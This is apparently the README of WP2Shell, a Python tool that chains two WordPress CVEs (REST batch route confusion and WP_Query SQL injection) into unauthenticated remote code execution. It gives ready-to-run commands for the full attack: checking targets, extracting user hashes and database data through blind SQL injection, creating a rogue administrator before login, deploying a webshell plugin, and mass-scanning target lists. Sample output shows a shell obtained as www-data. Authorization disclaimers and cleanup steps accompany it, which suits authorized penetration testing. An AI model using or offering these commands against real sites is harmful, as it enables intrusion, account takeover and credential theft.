WP2Shell - WordPress RCE Exploitation Tool
CVE-2026-63030 (REST Batch Route Confusion) + CVE-2026-60137 (WP_Query SQL Injection)

⚠️ WARNING: For authorized security testing only. Use only on systems you own or have explicit written permission to test. Unauthorized access is illegal.

https://img.shields.io/badge/python-3.7+-blue.svg
https://img.shields.io/badge/license-MIT-green.svg
https://img.shields.io/badge/security-testing-red.svg

📋 Table of Contents
Overview

Vulnerability Details

Quick Start

Installation

Manual Tool (wp2shell.py)

Commands

Examples

Automated Tool (auto_wp2shell.py)

Features

Examples

Network Options

Output Examples

Security Considerations

Troubleshooting

References

Credits

License

🔍 Overview
WP2Shell is a unified proof-of-concept tool that chains two critical WordPress vulnerabilities to achieve unauthenticated remote code execution without needing password cracking.

Key Features
Zero Dependencies - Pure Python stdlib (no requests, no pip install)

Unauthenticated RCE - No credentials needed (auto-creates admin)

No Hash Cracking - Pre-auth admin creation technique

Production Ready - HTTPS, self-signed certs, proxies, custom headers

Two Tools in One:

wp2shell.py - Full manual control with all features

auto_wp2shell.py - Fully automated exploitation chain

🎯 Vulnerability Details
CVE	Description	Affected Versions
CVE-2026-63030	REST Batch Route Confusion	6.9.0-6.9.4, 7.0.0-7.0.1
CVE-2026-60137	WP_Query author__not_in SQL Injection	6.8.0-6.8.5, 6.9.0-6.9.4, 7.0.0-7.0.1
Patched Versions: 6.8.6, 6.9.5, 7.0.2, 7.1-beta2+

Attack Chain
Route Confusion (CVE-2026-63030) - Desyncs REST batch processing

SQL Injection (CVE-2026-60137) - author__not_in parameter injection

Admin Creation - Forges oEmbed cache to create admin

Webshell Deployment - Uploads plugin for RCE

🚀 Quick Start
bash
# Clone the repository
git clone https://github.com/yourusername/wp2shell.git
cd wp2shell

# Make scripts executable
chmod +x wp2shell.py auto_wp2shell.py

# Quick check if target is vulnerable
python3 wp2shell.py check https://target.com

# Fully automated exploitation
python3 auto_wp2shell.py https://target.com --interactive

# Single command execution
python3 auto_wp2shell.py https://target.com --cmd "id"
📦 Installation
Requirements
Python 3.7 or higher

No external dependencies (uses only standard library)

Download
bash
# Using git
git clone https://github.com/yourusername/wp2shell.git
cd wp2shell

# Or download manually
wget https://raw.githubusercontent.com/yourusername/wp2shell/main/wp2shell.py
wget https://raw.githubusercontent.com/yourusername/wp2shell/main/auto_wp2shell.py
Verify Installation
bash
# Check version
python3 wp2shell.py --version

# Test with a local WordPress instance
python3 wp2shell.py check http://localhost:8080
🛠️ Manual Tool (wp2shell.py)
The comprehensive tool with full control over every step.

Commands
Command	Description	When to Use
check	Verify vulnerabilities (non-destructive)	First step to confirm vulnerability
read	Extract data via blind SQL injection	To gather information/credentials
shell	Achieve RCE via admin creation + webshell	To get shell access
sqli	Direct SQL injection against facilitating sink	For 6.8.x or custom endpoints
scan	Multi-threaded vulnerability scanning	For testing multiple targets
Command Examples
1. Check Vulnerabilities
bash
# Basic check
python3 wp2shell.py check https://target.com

# Advanced check with custom options
python3 wp2shell.py check https://target.com \
    --timeout 60 \
    --proxy http://127.0.0.1:8080 \
    --insecure \
    --sleep 5 \
    --variant categories
2. Read Database Information
bash
# Extract fingerprint (version, user, database)
python3 wp2shell.py read https://target.com --preset fingerprint

# Extract user hashes (for cracking)
python3 wp2shell.py read https://target.com --preset users --prefix wp_

# Custom SQL query
python3 wp2shell.py read https://target.com \
    --query "SELECT user_login, user_email FROM wp_users LIMIT 5"

# Extract with custom table prefix
python3 wp2shell.py read https://target.com \
    --preset users \
    --prefix wp_custom_
3. Get Shell Access
bash
# Interactive shell (auto-creates admin)
python3 wp2shell.py shell https://target.com --interactive

# Single command execution
python3 wp2shell.py shell https://target.com --cmd "id"

# Use existing admin credentials
python3 wp2shell.py shell https://target.com \
    --user admin \
    --password MyPassword123 \
    --cmd "whoami"

# Execute multiple commands
python3 wp2shell.py shell https://target.com \
    --interactive \
    --cmd "id && pwd && ls -la"
4. Direct SQL Injection (for 6.8.x)
bash
# Time-based injection
python3 wp2shell.py sqli https://target.com \
    --endpoint "/?some_route=1" \
    --param "author_not_in" \
    --preset users

# Boolean-based (faster)
python3 wp2shell.py sqli https://target.com \
    --endpoint "/?some_route=1" \
    --true-contains "found" \
    --query "SELECT @@version"
5. Mass Scanning
bash
# Scan from a file
python3 wp2shell.py scan targets.txt --threads 20 --prove

# Generate JSON report
python3 wp2shell.py scan targets.txt --json results.json

# Scan with custom options
python3 wp2shell.py scan targets.txt \
    --threads 50 \
    --timeout 10 \
    --prove \
    --json scan_results.json
🤖 Automated Tool (auto_wp2shell.py)
Fully automated exploitation with minimal interaction, built on top of wp2shell.py.

Features
Full Chain Execution: Check → Extract → Shell in one command

Smart Detection: Auto-detects table prefix and WordPress configuration

Graceful Fallbacks: Multiple exploitation paths if primary fails

Detailed Output: Progress indicators and colored status messages

Zero Configuration: Just point and shoot

Interactive Mode: Full shell after exploitation

Single Command Mode: Execute specific commands

Usage Examples
1. Quick Check and Single Command
bash
# Check and execute a single command
python3 auto_wp2shell.py https://target.com --cmd "id"

# Execute multiple commands
python3 auto_wp2shell.py https://target.com --cmd "whoami && pwd && ls -la /var/www"
2. Full Interactive Shell
bash
# Complete chain with interactive shell
python3 auto_wp2shell.py https://target.com --interactive

# With proxy for debugging
python3 auto_wp2shell.py https://target.com \
    --proxy http://127.0.0.1:8080 \
    --insecure \
    --interactive
3. Extract Users and Get Shell
bash
# Extract user hashes too
python3 auto_wp2shell.py https://target.com \
    --extract-users \
    --interactive

# Skip extraction for speed
python3 auto_wp2shell.py https://target.com \
    --skip-extract \
    --interactive
4. Use Existing Credentials
bash
# Skip admin creation, use known credentials
python3 auto_wp2shell.py https://target.com \
    --user admin \
    --password MyPassword123 \
    --interactive

# With custom table prefix
python3 auto_wp2shell.py https://target.com \
    --user admin \
    --password MyPassword123 \
    --prefix wp_custom_ \
    --interactive
5. Different Exploitation Variants
bash
# Use categories variant (if posts doesn't work)
python3 auto_wp2shell.py https://target.com \
    --variant categories \
    --interactive

# Force REST route parameter
python3 auto_wp2shell.py https://target.com \
    --rest-route \
    --interactive
🌐 Network Options
Common Options (Both Tools)
Option	Description	Default
--timeout	Request timeout in seconds	30
--proxy	HTTP proxy (e.g., http://127.0.0.1:8080)	None
--insecure	Skip TLS certificate verification	False
-H "K: V"	Custom request headers (repeatable)	None
--user-agent	Override User-Agent header	Browser UA
--retries	Number of retries on network errors	2
--delay	Delay between requests (rate limiting)	0
--no-color	Disable colored output	False
WP2Shell Specific Options
Option	Command	Description
--variant	all	Route confusion carrier (posts/categories)
--rest-route	all	Force /?rest_route= endpoint
--prefix	read, sqli	Database table prefix (default: wp_)
--max-length	read, sqli	Max chars to extract (default: 128)
--preset	read, sqli	Predefined queries (fingerprint/users)
--sleep	check, sqli	Time-based injection delay
Auto-WP2Shell Specific Options
Option	Description
--interactive, -i	Start interactive shell after exploitation
--cmd	Single command to execute
--extract-users	Extract user hashes during info gathering
--skip-extract	Skip information extraction step
--debug	Enable debug output
📊 Output Examples
Successful Check
text
[*] WordPress version: 6.9.4  VULNERABLE - full RCE chain
[+] Batch endpoint reachable and unauthenticated (HTTP 207)
[+] Route confusion ACTIVE (CVE-2026-63030 confirmed)
[+] SQL injection CONFIRMED (CVE-2026-60137)
[+] Time-based channel confirmed (2.23s vs 5.34s)
Successful Shell
text
[*] No credentials supplied - creating a fresh administrator pre-auth...
[+] Administrator created: wp2_a1b2c3 / Wp2!xY9#kLmNoPqR
[*] Authenticating as wp2_a1b2c3...
[+] Authenticated.
[*] Deploying webshell plugin...
[+] Webshell: https://target.com/wp-content/plugins/wp2shell_abcd/wp2shell_abcd.php
[+] Webshell working!

============================================================
Test command 'id' output:
============================================================
uid=33(www-data) gid=33(www-data) groups=33(www-data)
============================================================
Automated Full Chain Output
text
======================================================================
🚀 WP2SHELL - AUTOMATED EXPLOITATION CHAIN
Target: https://target.com
======================================================================

[*] Step 1/3: Checking vulnerabilities...
--------------------------------------------------
[*] WordPress version: 6.9.4  VULNERABLE - full RCE chain
[+] Batch endpoint reachable and unauthenticated (HTTP 207)
[+] Route confusion ACTIVE (CVE-2026-63030 confirmed)
[+] SQL injection CONFIRMED (CVE-2026-60137)
[+] Time-based channel confirmed (2.23s vs 5.34s)
[+] Target is confirmed vulnerable!

[*] Step 2/3: Extracting target information...
--------------------------------------------------
[+] MySQL version: 8.0.35
[+] DB user: wordpress@localhost
[+] DB name: wordpress
[+] Table prefix: wp_
[+] Found 3 user(s) in database
[+] Found admin user: admin

[*] Step 3/3: Getting shell access...
--------------------------------------------------
[+] Administrator created: wp2_a1b2c3 / Wp2!xY9#kLmNoPqR
[+] Authenticated.
[+] Webshell: https://target.com/wp-content/plugins/wp2shell_abcd/wp2shell_abcd.php
[+] Webshell working!

======================================================================
✅ EXPLOITATION COMPLETE - SHELL OBTAINED
======================================================================

📋 EXPLOITATION SUMMARY:
--------------------------------------------------
  Target:          https://target.com
  WordPress:       6.9.4
  Vulnerable:      ✅ YES
  Admin Created:   ✅
  Interactive:     Single command
--------------------------------------------------
🛡️ Security Considerations
What The Tool Does
Creates a new administrator account (if no credentials provided)

Uploads a plugin webshell (token-gated for security)

Executes commands as the web server user

Cleanup After Testing
bash
# 1. Remove the plugin
rm -rf /var/www/html/wp-content/plugins/wp2shell_*

# 2. Delete the created admin user (via WordPress admin panel or SQL)

# 3. SQL cleanup example:
mysql -u root -p -e "
USE wordpress;
DELETE FROM wp_users WHERE user_login LIKE 'wp2_%';
DELETE FROM wp_usermeta WHERE user_id IN (SELECT ID FROM wp_users WHERE user_login LIKE 'wp2_%');
"

# 4. Remove any other artifacts
rm -f /var/www/html/wp-content/uploads/*.zip
Legal Disclaimer
Authorized Testing Only: Use only on systems you own or have written permission to test

Responsible Disclosure: Report vulnerabilities to the vendor (WordPress security team)

No Warranty: This tool is provided "as is" for security research purposes

Compliance: Ensure compliance with all applicable laws and regulations

❓ Troubleshooting
Common Issues and Solutions
Issue	Likely Cause	Solution
TargetError: cannot reach	Network/firewall issues	Check connectivity, use --proxy
Batch endpoint returned 404	REST API disabled	Try --rest-route or --variant categories
SQL injection NOT confirmed	Patched or object cache	Check version, try --variant categories
Login failed after admin creation	Database sync delay	Wait 5-10 seconds and retry
Webshell not responding	Plugin not uploaded	Check plugin directory permissions
Command output is empty	Command path issue	Use full paths (e.g., /bin/ls)
Debug Mode
bash
# Use verbose output with proxy
python3 wp2shell.py check https://target.com --proxy http://127.0.0.1:8080

# Enable debug in automated mode
python3 auto_wp2shell.py https://target.com --debug --interactive

# Capture network traffic
mitmproxy -s "python3 wp2shell.py check https://target.com --proxy http://127.0.0.1:8080"
Testing Environment Setup
bash
# Using Docker for testing
docker run -p 8080:80 wordpress:6.9.4

# Or Docker Compose
cat > docker-compose.yml <<EOF
version: '3'
services:
  wp:
    image: wordpress:6.9.4
    ports:
      - "8080:80"
    environment:
      WORDPRESS_DB_HOST: db
      WORDPRESS_DB_USER: wordpress
      WORDPRESS_DB_PASSWORD: wordpress
      WORDPRESS_DB_NAME: wordpress
  db:
    image: mysql:5.7
    environment:
      MYSQL_DATABASE: wordpress
      MYSQL_USER: wordpress
      MYSQL_PASSWORD: wordpress
      MYSQL_ROOT_PASSWORD: root
EOF

docker-compose up -d
📖 References
Security Advisories
CVE-2026-63030 - NIST

CVE-2026-60137 - NIST

GHSA-ff9f-jf42-662q - GitHub Advisory

GHSA-fpp7-x2x2-2mjf - GitHub Advisory

Research
Assetnote Research - Original discovery

WordPress Security Blog - Official announcements

WP2Shell Technical Analysis - Detailed write-up

Tools & Techniques
SQL Injection Cheat Sheet

REST API Security

Webshell Guide

👥 Credits
Discovery
Adam Kues - Assetnote / Searchlight Cyber

Vulnerability discovery and initial research

Techniques
Hadrian / Icex0 - Route confusion detection

sergiointel - Pre-auth admin creation technique

Various community researchers - SQL injection exploitation methods

Implementation
0xsha - Unified PoC implementation

Contributors - Testing, documentation, improvements

📄 License
MIT License - See LICENSE for details.

Copyright (c) 2026

Permission is hereby granted, free of charge, to any person obtaining a copy
of this software and associated documentation files (the "Software"), to deal
in the Software without restriction, including without limitation the rights
to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
copies of the Software, and to permit persons to whom the Software is
furnished to do so, subject to the following conditions:

The above copyright notice and this permission notice shall be included in all
copies or substantial portions of the Software.

THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
SOFTWARE.

⚠️ Final Warning
REMEMBER: This tool is for security research and authorized testing only.

✅ DO use on systems you own

✅ DO use with written permission from the owner

✅ DO report vulnerabilities responsibly

❌ DON'T use on systems without authorization

❌ DON'T use for malicious purposes

❌ DON'T share exploit results publicly without permission

Unauthorized access is illegal and unethical. Use responsibly.

